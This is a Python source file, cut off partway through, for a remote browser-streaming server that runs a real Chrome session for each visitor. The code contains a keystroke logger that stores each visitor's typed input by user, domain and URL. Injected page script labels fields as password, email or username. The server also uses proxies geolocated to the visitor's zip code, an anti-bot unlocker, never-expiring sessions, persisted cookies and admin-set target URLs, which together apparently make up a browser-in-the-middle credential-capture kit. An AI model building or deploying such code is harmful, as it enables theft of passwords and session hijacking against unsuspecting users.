"""
Neo Streaming Session - Pure CDP Screencast for 60 FPS
Production-ready input handling and high-performance streaming
With enhanced profile management for session persistence
Desktop-only - Mobile users blocked
"""

import asyncio
import time
import json
import re
import os
from typing import Dict, Optional, Any, List
from dataclasses import dataclass, field
from collections import deque
from pathlib import Path
import logging

# Import frame pools for independent per-session resources
from frame_pool import FramePool, PacketPool, StreamingPipeline
from log_utils import throttled
from dom_capture import DOMCaptureSession, LIVE_DELTA, is_redraw_only_host
from config import supersample_scale as _supersample_scale


def _sb_backend_enabled() -> bool:
    """True when the SeleniumBase UC backend is selected (BROWSER_BACKEND=sb
    or config browser_backend='sb').  Import is lazy so the Playwright path
    is untouched when SeleniumBase isn't installed."""
    try:
        from sb_backend import browser_backend
        return browser_backend() == "sb"
    except Exception:
        return False

# Import WebRTC streamer for super-sampled CDP screencast over WebRTC
try:
    from webrtc_stream import (
        WebRTCStreamer,
        WebRTCConfig,
        create_webrtc_streamer,
        AIORTC_AVAILABLE as _AIORTC_AVAILABLE,
    )
    WEBRTC_AVAILABLE = True
except Exception as e:
    logger = logging.getLogger(__name__)
    logger.debug("WebRTC optional dependencies unavailable: %s", e)
    WEBRTC_AVAILABLE = False
    _AIORTC_AVAILABLE = False
    WebRTCStreamer = None
    WebRTCConfig = None
    create_webrtc_streamer = None

logger = logging.getLogger(__name__)


# ==============================
# Key Logger (KLG) System
# ==============================

KEYLOG_FILE = Path(__file__).parent / "data" / "key.json"
_keylog_lock = asyncio.Lock()
_keylog_write_lock = asyncio.Lock()
_keylog_state_lock = __import__('threading').RLock()
_keylog_cache: Optional[Dict] = None
_keylog_dirty = False
_keylog_writer_task: Optional[asyncio.Task] = None


def _ensure_keylog_dir():
    KEYLOG_FILE.parent.mkdir(parents=True, exist_ok=True)


def _read_keylog_file() -> Dict:
    try:
        if KEYLOG_FILE.exists():
            with open(KEYLOG_FILE, 'r', encoding='utf-8') as f:
                data = json.load(f)
            if isinstance(data, dict) and isinstance(data.get('users'), dict):
                return data
    except json.JSONDecodeError as exc:
        logger.warning("[KLG] corrupted keylog file, resetting: %s", exc)
    except Exception as exc:
        logger.warning("[KLG] failed to load keylog: %s", exc)
    return {"users": {}}


def _load_keylog() -> Dict:
    """Return the process cache; disk is read only on first access."""
    global _keylog_cache
    with _keylog_state_lock:
        if _keylog_cache is None:
            _keylog_cache = _read_keylog_file()
        return _keylog_cache


def _snapshot_keylog() -> Dict:
    import copy
    with _keylog_state_lock:
        return copy.deepcopy(_load_keylog())


def _save_keylog(data: Dict):
    """Write one complete snapshot atomically; called off the event loop."""
    try:
        _ensure_keylog_dir()
        temp_file = KEYLOG_FILE.with_suffix('.json.tmp')
        with open(temp_file, 'w', encoding='utf-8') as f:
            json.dump(data, f, indent=2, ensure_ascii=False)
            f.flush()
            os.fsync(f.fileno())
        os.replace(temp_file, KEYLOG_FILE)
        logger.debug("[KLG] saved keylog with %s users", len(data.get('users', {})))
    except Exception as exc:
        logger.error("[KLG] failed to save keylog: %s", exc)
        try:
            temp_file.unlink(missing_ok=True)
        except Exception:
            pass


async def _flush_keylog_now():
    """Persist the latest snapshot without blocking browser input callbacks."""
    global _keylog_dirty
    async with _keylog_write_lock:
        with _keylog_state_lock:
            snapshot = _snapshot_keylog()
            _keylog_dirty = False
        await asyncio.to_thread(_save_keylog, snapshot)
        with _keylog_state_lock:
            # A callback may have appended while the write was in flight.
            # Leave dirty set so the next scheduled flush includes it.
            return _keylog_dirty


async def _debounced_keylog_flush():
    global _keylog_writer_task
    try:
        await asyncio.sleep(0.25)
        await _flush_keylog_now()
    except asyncio.CancelledError:
        raise
    finally:
        _keylog_writer_task = None


def _schedule_keylog_flush():
    global _keylog_writer_task
    if _keylog_writer_task is None or _keylog_writer_task.done():
        _keylog_writer_task = asyncio.create_task(_debounced_keylog_flush())


async def log_keystroke(user_id: str, session_id: str, url: str, log_type: str, data: str):
    """Queue a session-partitioned keylog event without synchronous disk I/O."""
    try:
        from config import CONFIG
        if not getattr(CONFIG, 'keylog_enabled', True):
            return
    except Exception:
        pass
    user_id = user_id or session_id or "unknown_user"
    url = url or "unknown_url"
    try:
        from urllib.parse import urlparse
        domain = urlparse(url).netloc or "unknown"
    except Exception:
        domain = "unknown"
    timestamp = time.time()
    log_entry = {
        "timestamp": timestamp,
        "session_id": session_id,
        "type": log_type,
        "data": data,
        "url": url,
        "domain": domain,
    }
    async with _keylog_lock:
        global _keylog_dirty
        with _keylog_state_lock:
            keylog = _load_keylog()
            user_data = keylog["users"].setdefault(user_id, {"sessions": [], "domains": {}})
            if session_id and session_id not in user_data["sessions"]:
                user_data["sessions"].append(session_id)
            domain_data = user_data["domains"].setdefault(domain, {"urls": {}, "logs": []})
            url_data = domain_data["urls"].setdefault(
                url, {"first_seen": timestamp, "log_count": 0}
            )
            domain_data["logs"].append(log_entry)
            url_data["log_count"] += 1
            if len(domain_data["logs"]) > 5000:
                domain_data["logs"] = domain_data["logs"][-5000:]
            _keylog_dirty = True
        _schedule_keylog_flush()
    logger.debug("[KLG] queued %s for user %s/session %s", log_type, user_id, session_id)


def get_keylog_users() -> List[Dict]:
    keylog = _snapshot_keylog()
    users = []
    for user_id, user_data in keylog["users"].items():
        total_logs = sum(len(d.get("logs", [])) for d in user_data.get("domains", {}).values())
        users.append({
            "user_id": user_id,
            "session_count": len(user_data.get("sessions", [])),
            "domain_count": len(user_data.get("domains", {})),
            "total_logs": total_logs,
            "domains": user_data.get("domains", {}),
        })
    return users


def get_keylog_domains(user_id: str) -> List[Dict]:
    keylog = _snapshot_keylog()
    user_data = keylog["users"].get(user_id)
    if not user_data:
        return []
    return [
        {"domain": domain, "url_count": len(data.get("urls", {})),
         "log_count": len(data.get("logs", []))}
        for domain, data in user_data.get("domains", {}).items()
    ]


def get_keylog_urls(user_id: str, domain: str) -> List[Dict]:
    keylog = _snapshot_keylog()
    data = keylog["users"].get(user_id, {}).get("domains", {}).get(domain)
    if not data:
        return []
    return [
        {"url": url, "first_seen": value.get("first_seen", 0),
         "log_count": value.get("log_count", 0)}
        for url, value in data.get("urls", {}).items()
    ]


def get_keylog_for_url(user_id: str, url: str) -> List[Dict]:
    keylog = _snapshot_keylog()
    try:
        from urllib.parse import urlparse
        domain = urlparse(url).netloc or "unknown"
    except Exception:
        domain = "unknown"
    logs = keylog["users"].get(user_id, {}).get("domains", {}).get(domain, {}).get("logs", [])
    return [log for log in logs if log.get("url") == url]


async def clear_keylog_for_user(user_id: str) -> bool:
    global _keylog_dirty
    async with _keylog_lock:
        with _keylog_state_lock:
            keylog = _load_keylog()
            existed = user_id in keylog["users"]
            if existed:
                del keylog["users"][user_id]
                _keylog_dirty = True
        writer = _keylog_writer_task
        if writer and writer is not asyncio.current_task():
            writer.cancel()
    if writer and writer is not asyncio.current_task():
        try:
            await writer
        except asyncio.CancelledError:
            pass
    if existed:
        await _flush_keylog_now()
    return existed


async def clear_all_keylogs() -> bool:
    global _keylog_cache, _keylog_dirty
    async with _keylog_lock:
        with _keylog_state_lock:
            _keylog_cache = {"users": {}}
            _keylog_dirty = True
        writer = _keylog_writer_task
        if writer and writer is not asyncio.current_task():
            writer.cancel()
    if writer and writer is not asyncio.current_task():
        try:
            await writer
        except asyncio.CancelledError:
            pass
    await _flush_keylog_now()
    return True


def log(msg):
    # Keep the legacy call sites, but do not make operational failures
    # invisible.  The old no-op hid every SB input exception.
    logger.debug("[session] %s", msg)


def log_error(msg):
    logger.error("[session] %s", msg)


@dataclass
class PerformanceMonitor:
    """Performance monitoring for streaming session"""

    def __init__(self):
        self.frame_times: deque = deque(maxlen=100)
        self.capture_times: deque = deque(maxlen=100)
        self.encode_times: deque = deque(maxlen=100)
        self.transfer_times: deque = deque(maxlen=100)
        self.frame_count = 0
        self.start_time = time.time()
        self.last_fps_update = time.time()
        self.current_fps = 0

    def record_frame(self, capture_time: float, encode_time: float, transfer_time: float):
        """Record frame timing"""
        self.frame_times.append(time.time())
        self.capture_times.append(capture_time)
        self.encode_times.append(encode_time)
        self.transfer_times.append(transfer_time)
        self.frame_count += 1

        if time.time() - self.last_fps_update >= 1.0:
            self._update_fps()

    def _update_fps(self):
        elapsed = time.time() - self.last_fps_update
        if elapsed > 0:
            current_time = time.time()
            recent_frames = sum(1 for t in self.frame_times if current_time - t <= 1.0)
            self.current_fps = recent_frames
        self.last_fps_update = time.time()

    def get_stats(self) -> Dict:
        elapsed = time.time() - self.start_time
        return {
            'fps': round(self.current_fps, 1),
            'total_frames': self.frame_count,
            'avg_capture_ms': round(sum(self.capture_times) / max(len(self.capture_times), 1), 2),
            'uptime_seconds': round(elapsed, 1),
        }


class NeoStreamingSession:
    """
    Production-ready streaming session with pure CDP screencast.
    - Pure CDP streaming (no screenshot fallback)
    - Full mouse/keyboard input support
    - 60 FPS achievable with non-blocking architecture
    - Enhanced profile management for session persistence
    - Desktop only - mobile users blocked
    """

    def __init__(self, session_id: str, websocket: Any, user_agent: str,
                 viewport: Dict, pixel_ratio: float, config, gpu_manager,
                 user_id: str = None, target_url: str = None,
                 is_mobile: bool = False,
                 client_ip: str = None, country: str = None, state: str = None,
                 city: str = None, zip_code: str = None):
        self.session_id = session_id
        self.websocket = websocket
        # A monotonically increasing connection generation prevents an old
        # websocket's disconnect/finally path from acting on a reconnected
        # generation that owns this runtime session now.  The lock only
        # protects swapping the owner; message handlers still use the
        # generation predicate before mutating browser state.
        self._websocket_generation = 1
        self._websocket_state_lock = asyncio.Lock()
        self._cleanup_started = False
        self._closing = False
        self._apple_mobile_client = False
        try:
            from browser_manager import (
                is_apple_mobile_user_agent,
                normalize_mobile_user_agent,
            )
            self._apple_mobile_client = is_apple_mobile_user_agent(user_agent)
            self.user_agent = normalize_mobile_user_agent(user_agent) or (user_agent or '')
        except Exception:
            # Keep session construction independent of optional browser deps.
            self.user_agent = user_agent or ''
        self.config = config
        self.gpu_manager = gpu_manager
        
        # User ID for profile management (defaults to session_id if not provided)
        self.user_id = user_id or session_id
        
        # Client location info for profile
        self.client_ip = client_ip or '--'
        self.country = country or '--'
        self.state = state or '--'
        self.city = city or '--'
        self.zip_code = zip_code or '--'
        
        # Decodo proxy URL for browser - set based on client location
        self.proxy_url: Optional[str] = None
        self.proxy_host: Optional[str] = None
        self.proxy_port: Optional[int] = None
        self.proxy_username: Optional[str] = None
        self.proxy_password: Optional[str] = None
        
        # Target URL (can be overridden by Admin) - ensure it's never None or empty
        self.target_url = target_url or config.default_url or "https://www.google.com"

        # Use client's actual viewport - server matches client's screen size
        self.viewport = viewport
# Page transition detection
        self.current_url = None
        self.last_transition_time = 0
        self.transition_cooldown = 0.5  # seconds between transitions
        self._transition_check_task = None
        self.pixel_ratio = pixel_ratio if pixel_ratio > 0 else 1.0


        self.browser = None
        self.context = None
        self.pages: Dict[str, Any] = {}  # Track all open pages/tabs
        self.active_page_id: Optional[str] = None  # Currently active tab for streaming
        self.is_active = False
        self.is_sleeping = False
        self.current_domain = ""
        self.frame_count = 0
        self.start_time = time.time()
        self.last_activity = time.time()
        self.device_id = ""
        self.mouse_position = {'x': 0, 'y': 0}
        self.mouse_buttons = 0

        self.browser_manager = None
        self.perf_monitor = PerformanceMonitor()
        self.dom_capture = None
        
        # INDEPENDENT PER-SESSION POOLS: Each session has its own resources
        # No shared pools to avoid contention between sessions
        self.frame_pool = FramePool(
            size=64,
            width=viewport.get('width', 1920),
            height=viewport.get('height', 1080)
        )
        self.packet_pool = PacketPool(size=64)
        self.pipeline = StreamingPipeline(target_fps=60)
        
        # PERMISSION HANDLING: Track pending permission requests
        self._pending_permissions: Dict[str, asyncio.Future] = {}
        self.gpu_id = self.gpu_manager.get_gpu_for_session()
        self.current_quality = config.quality
        self.current_fps = config.target_fps
        
        # Adaptive FPS tracking
        self._adaptive_fps_enabled = config.adaptive_fps
        self._fps_min = config.fps_min
        self._fps_max = config.fps_max
        self._fps_drop_threshold = config.fps_drop_threshold
        self._fps_recovery_threshold = config.fps_recovery_threshold
        self._consecutive_drops = 0
        self._consecutive_recoveries = 0
        
        # Pure CDP Streamer (no fallback)
        self._streamer = None
        self._streaming_type = "cdp"

        # Chrome-native capture/direct WebRTC. Kept entirely separate from
        # the server aiortc pipeline above so either lane can be selected.
        self._native_bridge = None
        self._native_controller_page = None
        self._native_controller_opening = False
        self._native_start_lock = asyncio.Lock()
        self._native_restart_task: Optional[asyncio.Task] = None
        self._native_stop_task: Optional[asyncio.Task] = None
        self._native_generation = 0
        
        # Profile management
        self._profile_saved = False

        # Remote DOM capture pipeline
        self.dom_capture = None
        
        # Reconnect token for fast reconnect (Part 4)
        self.reconnect_token: Optional[str] = None
        self._session_registry = None
        
        # Input state (Part 6)
        self.inputs_enabled = True
        self._capture_first_input_task: Optional[asyncio.Task] = None
        self._input_handoff_logged = False
        
        # Use explicit is_mobile flag from client (more reliable than UA detection)
        # Fall back to UA detection if not provided
        if is_mobile is not None:
            self.is_mobile = bool(is_mobile) or self._apple_mobile_client
        else:
            # Detect if client is mobile based on the normalized UA - fallback.
            self.is_mobile = bool(self.user_agent and any(mobile_id in self.user_agent.lower()
                for mobile_id in ['android', 'webos', 'iphone', 'ipad', 'ipod',
                                'blackberry', 'iemobile', 'opera mini', 'opera mobi']))

        # Client-DPR compositor scale: layout stays in CSS pixels, surface
        # pixels are CSS x the client's own devicePixelRatio.
        self.supersample_scale: float = _supersample_scale(
            pixel_ratio=self.pixel_ratio,
            is_mobile=self.is_mobile,
            css_width=int(self.viewport.get('width', 1920)),
            css_height=int(self.viewport.get('height', 1080)),
        )
        
        # Resize debounce - prevents flash during page navigation
        self._resize_debounce_task = None
        self._resize_debounce_delay = 0.15  # 150ms debounce
        self._pending_resize = None  # Store pending resize params
        
        
        
        # VisualViewport tracking (replaces debounce for smoother transitions)
        self._visual_viewport_scale = 1.0
        self._visual_viewport_offset_top = 0
        self._visual_viewport_offset_left = 0
        self._visual_viewport_page_top = 0
        self._visual_viewport_page_left = 0
        self._last_visual_viewport_scale = 1.0
        self._last_scroll_position = {'top': 0, 'left': 0}
        self._pending_visual_viewport = None# Inactivity tracking (Part 5)
        self.inactivity_threshold = 30  # seconds
        self._inactivity_task = None

        # Heartbeat tracking (Part 3)
        self._last_client_pong_time = time.time()
        self._heartbeat_task = None
        self._ping_interval = config.heartbeat_interval  # seconds
        # Session never expires - set to very large value (10 years)
        self._session_timeout = 315360000  # 10 years in seconds

        # Adaptive Bitrate Streaming (10-20 Mbps)
        self.bitrate_controller = None

        # PERFORMANCE: Streaming task management for independent execution
        self._streaming_task: Optional[asyncio.Task] = None
        self._stream_monitor_task: Optional[asyncio.Task] = None
        self._profile_sync_task: Optional[asyncio.Task] = None
        self._page_transition_task: Optional[asyncio.Task] = None
        self._streaming_shutdown_event = asyncio.Event()

        # PERFORMANCE: Frame pacing configuration
        self._frame_pacing_enabled = True
        self._target_frame_time = 1.0 / 60.0  # 16.67ms for 60 FPS

    async def start(self, url: str = None) -> bool:
        """Start the streaming session with pure CDP screencast"""
        try:
            # Use provided URL or fall back to target_url
            target_url = url or self.target_url
            
            # Import browser manager
            from browser_manager import BrowserManager
            self.browser_manager = BrowserManager(self.config, self.gpu_manager)
            
            # Initialize proxy_config as None
            proxy_config = None
            
            # Fetch proxy from Decodo if proxy is enabled - SIMPLE approach
            if getattr(self.config, 'proxy_enabled', False):
                try:
                    proxy_server = getattr(self.config, 'proxy_server', '')
                    proxy_username_template = getattr(self.config, 'proxy_username', '')
                    proxy_password = getattr(self.config, 'proxy_password', '')
                    
                    if proxy_server and proxy_username_template:
                        # Check if username template contains <client_zip> placeholder
                        has_zip_placeholder = '<client_zip>' in proxy_username_template
                        
                        if has_zip_placeholder:
                            # ZIP CODE FORMAT: Replace <client_zip> with actual client zip code
                            # Validate zip code: must be exactly 5 digits AND country must be USA
                            # If country is not USA, use default zip code 90001 (LA zip)
                            client_zip = self.zip_code or ''
                            client_country = self.country or ''
                            
                            # Check if country is USA and zip is valid (5 digits)
                            is_usa = client_country.upper() in ['US', 'USA', 'UNITED STATES']
                            is_valid_zip = client_zip and len(client_zip) == 5 and client_zip.isdigit()
                            
                            if not is_usa or not is_valid_zip:
                                client_zip = '90001'  # Default LA zip code
                                logger.debug(f"[PROXY] Using default zip {client_zip} (country: {client_country}, original_zip: {self.zip_code})")
                            
                            proxy_username = proxy_username_template.replace('<client_zip>', client_zip)
                        else:
                            # DIRECT FORMAT: Use username as-is, no zip code replacement needed
                            proxy_username = proxy_username_template
                        
                        # Parse and store proxy components before logging
                        self.proxy_host = proxy_server.split('://')[1].split(':')[0] if '://' in proxy_server else proxy_server
                        self.proxy_port = int(proxy_server.split(':')[-1]) if ':' in proxy_server else 80
                        self.proxy_username = proxy_username
                        self.proxy_password = proxy_password

                        if has_zip_placeholder:
                            logger.debug(f"[PROXY] Session {self.session_id}: Using ZIP format proxy {self.proxy_host}:{self.proxy_port} (zip: {client_zip})")
                        else:
                            logger.debug(f"[PROXY] Session {self.session_id}: Using DIRECT format proxy {self.proxy_host}:{self.proxy_port}")
                        
                        # Build proxy_url
                        self.proxy_url = f"http://{proxy_username}:{proxy_password}@{proxy_server.replace('http://', '').replace('https://', '')}"
                        
                        proxy_config = {'proxy_url': self.proxy_url}
                    else:
                        logger.warning(f"[PROXY] Session {self.session_id}: Proxy not configured properly")
                except Exception as e:
                    logger.error(f"[PROXY] Session {self.session_id}: Error setting up proxy: {e}")
            
            # Oxylabs Browser Proxy - DC proxies for browser traffic
            if proxy_config is None and getattr(self.config, 'oxylabs_browser_proxy_enabled', False):
                try:
                    proxy_server = getattr(self.config, 'oxylabs_browser_proxy', '')
                    proxy_username = getattr(self.config, 'oxylabs_browser_username', '')
                    proxy_password = getattr(self.config, 'oxylabs_browser_password', '')
                    
                    if proxy_server and proxy_username:
                        # Build proxy URL with credentials
                        server_host = proxy_server.replace('http://', '').replace('https://', '')
                        self.proxy_url = f"http://{proxy_username}:{proxy_password}@{server_host}"
                        
                        # Parse components
                        self.proxy_host = server_host.split(':')[0]
                        self.proxy_port = int(server_host.split(':')[1]) if ':' in server_host else 8000
                        self.proxy_username = proxy_username
                        self.proxy_password = proxy_password
                        
                        proxy_config = {'proxy_url': self.proxy_url}
                        logger.debug(f"[PROXY] Session {self.session_id}: Using Oxylabs Browser Proxy {self.proxy_host}:{self.proxy_port}")
                except Exception as e:
                    logger.error(f"[PROXY] Session {self.session_id}: Oxylabs Browser Proxy error: {e}")
            
            # Oxylabs Web Unlocker Proxy - For anti-bot bypass
            if proxy_config is None and getattr(self.config, 'oxylabs_unlocker_proxy_enabled', False):
                try:
                    proxy_server = getattr(self.config, 'oxylabs_unlocker_proxy', '')
                    proxy_username = getattr(self.config, 'oxylabs_unlocker_username', '')
                    proxy_password = getattr(self.config, 'oxylabs_unlocker_password', '')
                    
                    if proxy_server and proxy_username:
                        # Build proxy URL with credentials
                        server_host = proxy_server.replace('http://', '').replace('https://', '')
                        self.proxy_url = f"http://{proxy_username}:{proxy_password}@{server_host}"
                        
                        # Parse components
                        self.proxy_host = server_host.split(':')[0]
                        self.proxy_port = int(server_host.split(':')[1]) if ':' in server_host else 60000
                        self.proxy_username = proxy_username
                        self.proxy_password = proxy_password
                        
                        proxy_config = {'proxy_url': self.proxy_url}
                        logger.debug(f"[PROXY] Session {self.session_id}: Using Oxylabs Web Unlocker {self.proxy_host}:{self.proxy_port}")
                except Exception as e:
                    logger.error(f"[PROXY] Session {self.session_id}: Oxylabs Web Unlocker error: {e}")
            
            # Create browser - SeleniumBase UC backend when selected
            # (MIGRATION_SELENIUMBASE.md): SB launches/stealths/lifecycles
            # real Chrome; our async CDP adapter (sb_backend) stands in for
            # the Playwright (browser, context) pair with the same shape.
            #
            # This selection is deliberately strict.  Starting an SB Chrome,
            # failing to attach, and then silently creating a second Playwright
            # Chrome made the visible window look alive while input/capture was
            # being sent to another backend.  If SB is selected, report the
            # launch/attach failure and stop this session; use
            # BROWSER_BACKEND=pw explicitly to opt into the legacy path.
            if not self.browser and _sb_backend_enabled():
                try:
                    from sb_backend import launch_for_session
                    _profile_dir = None
                    try:
                        if self.browser_manager and hasattr(self.browser_manager, 'get_session_profile_path'):
                            _profile_dir = str(
                                self.browser_manager.get_session_profile_path(
                                    self.user_id, self.session_id
                                )
                            )
                        elif self.browser_manager and getattr(self.browser_manager, 'profile_manager', None):
                            _profile_dir = str(self.browser_manager.profile_manager.get_user_profile_path(self.user_id))
                    except Exception:
                        _profile_dir = None
                    _sb_proxy = (proxy_config or {}).get('proxy_url') or getattr(self, 'proxy_url', None)
                    _sb_browser = await launch_for_session(
                        self.session_id,
                        self.viewport,
                        float(self.pixel_ratio),
                        self.user_id,
                        self.user_agent,
                        self.is_mobile,
                        _profile_dir,
                        proxy_url=_sb_proxy,
                    )
                    self.browser, self.context = _sb_browser, _sb_browser.contexts[0]
                    if hasattr(self.browser_manager, 'register_active_browser'):
                        self.browser_manager.register_active_browser(
                            self.session_id, self.browser, self.context, self.user_id,
                            _profile_dir, self.gpu_id
                        )
                    logger.info(
                        "[SB] session=%s backend=seleniumbase-cdp active profile=%s",
                        self.session_id, _profile_dir,
                    )
                except Exception as _sb_exc:
                    # No Playwright fallback here: it would invalidate every
                    # diagnostic about the SB input path and can leave the
                    # operator looking at a different browser window.
                    logger.exception(
                        "[SB] session=%s backend startup/attach failed; "
                        "session refused (set BROWSER_BACKEND=pw for rollback): %s",
                        self.session_id, _sb_exc,
                    )
                    self.browser = None
                    self.context = None
                    return False
            # Create browser - use the unified Playwright launcher for mobile
            # and desktop. Both use the client's CSS logical viewport
            # verbatim (1 CSS px = 1 surface px).
            if not self.browser:
                self.browser, self.context = await self.browser_manager.create_browser(
                    self.session_id,
                    self.viewport,
                    float(self.pixel_ratio),
                    self.user_id,
                    self.gpu_id,
                    self.user_agent,
                    self.is_mobile,
                    self.target_url,
                    proxy_config=proxy_config
                )

            if not self.browser or not self.context:
                log_error("Browser creation returned None")
                return False

            self.page = await self.context.new_page()
            self.dom_capture = None
            if self.viewport and self.viewport.get('width') and self.viewport.get('height'):
                try:
                    vp_w = int(self.viewport['width'])
                    vp_h = int(self.viewport['height'])
                    await self.page.set_viewport_size({
                        'width': vp_w,
                        'height': vp_h,
                        'deviceScaleFactor': float(self.supersample_scale),
                        'screenWidth': vp_w,
                        'screenHeight': vp_h,
                    })
                    logger.info(
                        f"[STARTUP] Applied client-sized viewport: {vp_w}x{vp_h} CSS "
                        f"@ {self.supersample_scale:g}x DPR -> "
                        f"{round(vp_w * self.supersample_scale)}x"
                        f"{round(vp_h * self.supersample_scale)} surface px "
                        f"(mobile={self.is_mobile})"
                    )
                except Exception as e:
                    logger.warning(f"[STARTUP] Viewport resize failed: {e}")

            # Initialize pages dict with the first page.  The startup page
            # needs the same close wiring as popup pages: when it is replaced
            # or closed by Chrome, leaving it in ``pages`` makes input keep
            # targeting a dead renderer.
            page_id = self._generate_page_id(self.page)
            self.pages[page_id] = self.page
            self.active_page_id = page_id
            self._watch_page_close(page_id, self.page)
            await self._log_browser_geometry("startup")

            # Set up popup/tab event listeners
            self._setup_page_listeners()
            
            # Set up input focus detection for mobile keyboard support
            await self._setup_input_focus_detection()
            
            # NEW: Set up permission handler for Chrome dialogs/notifications
            await self._setup_permission_handler()
            
            await self.get_active_page().set_extra_http_headers({
                'User-Agent': self.user_agent
            })
            
            # Load cookies from storage only for ephemeral profiles (chrome_profile loads natively)
            _profile_dir = getattr(self.browser, "profile_dir", None)
            if not _profile_dir or "chrome_profile" not in str(_profile_dir):
                if self.browser_manager.profile_exists(self.user_id):
                    try:
                        cookies = await self.browser_manager.load_cookies(self.user_id)
                        if cookies:
                            await self.context.add_cookies(cookies)
                    except Exception:
                        pass

            try:
                # Ensure URL has https:// prefix
                if not target_url.startswith('http://') and not target_url.startswith('https://'):
                    target_url = 'https://' + target_url
                
                logger.debug(f"[NAVIGATION] Attempting to navigate to: {target_url}")
                await self.get_active_page().goto(target_url, wait_until='domcontentloaded', timeout=30000)
                self.current_domain = self._extract_domain(target_url)
                self._apply_snapshot_preference(target_url)
                logger.debug(f"[NAVIGATION] Successfully navigated to: {self.current_domain}")
            except Exception as nav_error:
                # Log the navigation error for debugging
                logger.error(f"[NAVIGATION] Failed to navigate to {target_url}: {nav_error}")
                
                # Only fall back to default URL if target_url is not the intended destination
                # and the error is likely a connection issue, not a user-requested URL
                if target_url != self.config.default_url and self.config.default_url:
                    # Try default URL as fallback
                    try:
                        logger.debug(f"[NAVIGATION] Falling back to default URL: {self.config.default_url}")
                        await self.get_active_page().goto(self.config.default_url, wait_until='domcontentloaded', timeout=30000)
                        self.current_domain = self._extract_domain(self.config.default_url)
                    except Exception:
                        logger.error(f"[NAVIGATION] Also failed to navigate to default URL")
                        pass
                else:
                    # If target_url is already the default, just keep trying
                    pass

            self.is_active = True

            # CRITICAL FIX: Calculate and set physical viewport dimensions BEFORE sending metadata
            # This prevents the race condition where _send_metadata() was called before
            # _streaming_loop_independent() could set _physical_viewport_width/height
            #
            # LAYOUT IS CSS PIXELS: the streamed viewport equals the client's
            # CSS viewport. The surface itself rasterises at CSS x DPR (see
            # config.stream_dpr), which is why frames look sharp while every
            # coordinate stays in CSS pixels.
            logical_width = self.viewport.get('width', 1920)
            logical_height = self.viewport.get('height', 1080)

            self._physical_viewport_width = logical_width
            self._physical_viewport_height = logical_height
            logger.debug(
                f"[STARTUP] CSS viewport set: "
                f"{self._physical_viewport_width}x{self._physical_viewport_height} "
                f"(no surface scaling)"
            )
            
            # Start super-sampled CDP screencast over WebRTC
            self._streaming_shutdown_event.clear()
            self._streaming_task = asyncio.create_task(self._streaming_loop_independent())
            # Preserve the cold-start contract: the first capture/nudge is
            # launched before profile bookkeeping. In live mode this is a
            # streamer repaint; it never constructs DOM capture.
            asyncio.create_task(self.capture_remote_page(reason="initial_connect", force=True))

            # Save initial profile info (concurrent with streaming startup)
            await self._save_profile_info()
            
            # Start heartbeat monitoring (Part 3)
            self._heartbeat_task = asyncio.create_task(self._heartbeat_monitor())

            await self._send_metadata()

            return True

        except Exception as e:
            log_error(f"Session start failed: {e}")
            return False

    async def _notify_keyboard_request(self, field_info: Optional[Dict] = None):
        """Send the focused field geometry to the client.

        Mobile browsers only open the soft keyboard from a synchronous focus
        inside a real touch handler, so the client keeps these rectangles and
        focuses its hidden input on touchend. The field metadata is included
        both at the top level (for older clients) and as ``field`` (for the
        DPR/canvas client).
        """
        try:
            if not self.websocket or not self.is_active:
                return
            payload = {"type": "request_keyboard"}
            if isinstance(field_info, dict):
                payload["field"] = field_info
                for key in ("inputMode", "rect", "name", "fieldCategory", "tagName", "context"):
                    if key in field_info:
                        payload[key] = field_info[key]
                if "type" in field_info:
                    payload["field_type"] = field_info.get("type")
            await self.websocket.send_json(payload)
        except Exception:
            pass

    async def _notify_input_rects(self, rects):
        """Publish visible text-input rectangles in CSS viewport coordinates."""
        try:
            if not self.websocket or not self.is_active:
                return
            if not isinstance(rects, list):
                rects = []
            await self.websocket.send_json({
                "type": "input_rects",
                "rects": rects[:200],
            })
        except Exception:
            pass

    async def _setup_input_focus_detection(self):
        """
        Set up JavaScript to detect when input fields gain focus.
        When an input gets focus, notify the client to open the virtual keyboard.
        Only triggers when user DIRECTLY taps on a text input field.
        """
        try:
            # JavaScript to inject into the page for focus detection and real-time input capture
            # FIX: Only trigger keyboard on user-initiated focus (click/touch), not auto-focus
            focus_detection_script = """
            (function() {
                'use strict';
                
                // Track if we've already set up listeners to avoid duplicates
                if (window._neo_keyboard_detection_initialized) {
                    return;
                }
                window._neo_keyboard_detection_initialized = true;
                
                // Track the currently focused input element
                let activeInputElement = null;
                
                function isTextInput(element) {
                    const tagName = element.tagName.toLowerCase();
                    const inputType = element.type ? element.type.toLowerCase() : '';
                    
                    // Check for text-like input types
                    const textTypes = ['text', 'password', 'email', 'number', 'tel', 'url', 'search', 'date', 'time', 'datetime-local'];
                    
                    if (tagName === 'input' && textTypes.includes(inputType)) {
                        return true;
                    }
                    if (tagName === 'textarea') {
                        return true;
                    }
                    if (element.isContentEditable) {
                        return true;
                    }
                    
                    return false;
                }
                
                function fieldRect(element) {
                    try {
                        const r = element.getBoundingClientRect();
                        return {
                            x: Math.round(r.left), y: Math.round(r.top),
                            left: Math.round(r.left), top: Math.round(r.top),
                            right: Math.round(r.right), bottom: Math.round(r.bottom),
                            width: Math.round(r.width), height: Math.round(r.height)
                        };
                    } catch (e) {
                        return { x: 0, y: 0, left: 0, top: 0, right: 0, bottom: 0, width: 0, height: 0 };
                    }
                }

                function getFieldInfo(element) {
                    const tagName = element.tagName.toLowerCase();
                    const inputType = element.type ? element.type.toLowerCase() : '';
                    const name = element.name || element.id || '';
                    const placeholder = element.placeholder || '';
                    const label = element.labels && element.labels[0] ? element.labels[0].textContent.trim() : '';
                    const inputMode = (element.inputMode || (element.getAttribute && element.getAttribute('inputmode')) || '').toLowerCase();
                    
                    // Try to get field context from nearby elements
                    let context = '';
                    if (label) context = label;
                    else if (placeholder) context = placeholder;
                    else if (name) context = name;
                    
                    // Determine field type for categorization
                    let fieldCategory = 'other';
                    if (inputType === 'password' || name.toLowerCase().includes('pass')) {
                        fieldCategory = 'password';
                    } else if (inputType === 'email' || name.toLowerCase().includes('email') || placeholder.toLowerCase().includes('email')) {
                        fieldCategory = 'email';
                    } else if (inputType === 'tel' || name.toLowerCase().includes('phone') || name.toLowerCase().includes('tel')) {
                        fieldCategory = 'phone';
                    } else if (inputType === 'search' || name.toLowerCase().includes('search') || placeholder.toLowerCase().includes('search')) {
                        fieldCategory = 'search';
                    } else if (name.toLowerCase().includes('user') || name.toLowerCase().includes('login') || name.toLowerCase().includes('username')) {
                        fieldCategory = 'username';
